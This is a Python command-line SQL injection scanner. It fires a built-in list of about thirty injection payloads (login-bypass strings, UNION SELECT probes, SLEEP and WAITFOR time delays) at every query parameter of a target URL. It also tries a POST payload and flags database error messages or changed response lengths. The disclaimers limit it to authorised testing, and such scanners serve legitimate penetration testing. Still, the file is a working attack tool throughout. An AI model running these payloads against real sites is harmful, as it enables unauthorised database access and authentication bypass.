#!/usr/bin/env python3
"""
SQL Injection Testing Tool
Automated SQL injection testing with multiple payload types
FOR EDUCATIONAL PURPOSES ONLY - Only use on systems you own or have permission to test
"""

import requests
import sys
import argparse
import urllib.parse
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

class SQLiTester:
    def __init__(self, url, timeout=10):
        self.url = url
        self.timeout = timeout
        self.vulnerable_params = []
        
        # SQL Injection payloads
        self.payloads = [
            "'",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "admin' #",
            "' UNION SELECT null--",
            "' UNION SELECT null,null--",
            "' UNION SELECT null,null,null--",
            "' AND 1=2 UNION SELECT null,null--",
            "1' OR '1'='1",
            "1' OR '1'='1' --",
            "1' OR '1'='1' /*",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "') OR '1'='1--",
            "') OR ('1'='1--",
            "' OR '1'='1' LIMIT 1--",
            "' OR '1'='1' LIMIT 1#",
            "1' AND '1'='1",
            "1' AND '1'='2",
            "' AND 1=1--",
            "' AND 1=2--",
            "1' AND 1=1--",
            "1' AND 1=2--",
            "' OR SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--",
            "1' AND SLEEP(5)--",
            "1' AND SLEEP(5)#",
        ]
        
        # Error patterns that indicate SQL injection
        self.error_patterns = [
            'sql syntax',
            'mysql_fetch',
            'mysql_num_rows',
            'mysql_fetch_array',
            'mysql_fetch_assoc',
            'mysql_fetch_row',
            'mysql_query',
            'mysql_result',
            'pg_query',
            'pg_exec',
            'pg_fetch',
            'ora_execsql',
            'ora_fetch',
            'mssql_query',
            'mssql_execute',
            'mssql_fetch',
            'odbc_exec',
            'odbc_fetch',
            'sqlite_exec',
            'sqlite_query',
            'sqlite_fetch',
            'warning:',
            'error in your sql syntax',
            'you have an error in your sql syntax',
            'quoted string not properly terminated',
            'unclosed quotation mark',
            'syntax error',
            'sql error',
            'database error',
            'sqlstate',
            'ora-',
            'oracle error',
            'postgresql error',
            'mysql error',
            'sqlite error',
            'mssql error',
            'sql server error',
            'odbc error',
            'access violation',
            'fatal error',
            'mysql_fetch',
            'pg_exec',
            'ora_exec',
        ]
    
    def test_parameter(self, param_name, param_value=None):
        """Test a single parameter for SQL injection"""
        parsed_url = urlparse(self.url)
        params = parse_qs(parsed_url.query)
        
        # Get base URL without query string
        base_url = urlunparse((parsed_url.scheme, parsed_url.netloc, 
                              parsed_url.path, parsed_url.params, '', ''))
        
        vulnerable = False
        
        for payload in self.payloads:
            # Test with payload
            test_params = params.copy()
            if param_value:
                test_params[param_name] = [payload]
            else:
                test_params[param_name] = [payload]
            
            # Build test URL
            test_url = base_url + '?' + urlencode(test_params, doseq=True)
            
            try:
                # Send GET request
                response = requests.get(test_url, timeout=self.timeout, allow_redirects=False)
                
                # Check for error patterns
                response_text = response.text.lower()
                for pattern in self.error_patterns:
                    if pattern in response_text:
                        print(f"[!] Possible SQLi in parameter '{param_name}' with payload: {payload}")
                        print(f"    URL: {test_url[:100]}...")
                        vulnerable = True
                        break
                
                # Check for different response length (potential blind SQLi)
                if len(response.text) != len(requests.get(self.url, timeout=self.timeout).text):
                    print(f"[!] Possible Blind SQLi in parameter '{param_name}' (response length differs)")
                    vulnerable = True
                
            except requests.exceptions.RequestException as e:
                print(f"[!] Error testing {param_name}: {e}")
                continue
        
        # Test POST if GET doesn't work
        if not vulnerable:
            try:
                data = {param_name: "' OR '1'='1"}
                response = requests.post(self.url, data=data, timeout=self.timeout)
                response_text = response.text.lower()
                for pattern in self.error_patterns:
                    if pattern in response_text:
                        print(f"[!] Possible SQLi in POST parameter '{param_name}'")
                        vulnerable = True
                        break
            except:
                pass
        
        if vulnerable:
            self.vulnerable_params.append(param_name)
        
        return vulnerable
    
    def test_all_parameters(self):
        """Test all parameters in the URL"""
        parsed_url = urlparse(self.url)
        params = parse_qs(parsed_url.query)
        
        if not params:
            print("[!] No parameters found in URL")
            print("[*] Testing POST parameters...")
            # Try common POST parameters
            common_params = ['id', 'user', 'username', 'password', 'email', 
                           'search', 'query', 'category', 'product', 'page']
            for param in common_params:
                self.test_parameter(param)
        else:
            print(f"[*] Found {len(params)} parameters to test")
            for param_name in params.keys():
                print(f"\n[*] Testing parameter: {param_name}")
                self.test_parameter(param_name)
    
    def run(self):
        """Run SQL injection tests"""
        print(f"\n{'='*60}")
        print(f"[*] SQL Injection Testing Tool")
        print(f"{'='*60}")
        print(f"[*] Target URL: {self.url}")
        print(f"[*] Testing {len(self.payloads)} payloads\n")
        
        self.test_all_parameters()
        
        print(f"\n{'='*60}")
        print("[*] Testing complete!")
        print(f"{'='*60}")
        if self.vulnerable_params:
            print(f"[+] Vulnerable parameters found: {', '.join(self.vulnerable_params)}")
        else:
            print("[-] No obvious SQL injection vulnerabilities detected")
            print("[*] Note: This tool may not detect all SQLi vulnerabilities")
            print("[*] Manual testing with Burp Suite is recommended")

def main():
    parser = argparse.ArgumentParser(
        description='SQL Injection Testing Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
WARNING: This tool is for educational purposes only.
Only use on systems you own or have explicit written permission to test.
Unauthorized testing is illegal.
        """
    )
    parser.add_argument('url', help='Target URL to test')
    parser.add_argument('-t', '--timeout', type=int, default=10,
                       help='Request timeout in seconds (default: 10)')
    
    args = parser.parse_args()
    
    # Warning
    print("=" * 60)
    print("WARNING: SQL INJECTION TESTING TOOL")
    print("=" * 60)
    print("This tool is for EDUCATIONAL PURPOSES ONLY.")
    print("Only use on systems you OWN or have EXPLICIT PERMISSION to test.")
    print("Unauthorized testing is ILLEGAL.")
    print("=" * 60)
    print()
    
    tester = SQLiTester(args.url, args.timeout)
    tester.run()

if __name__ == "__main__":
    main()

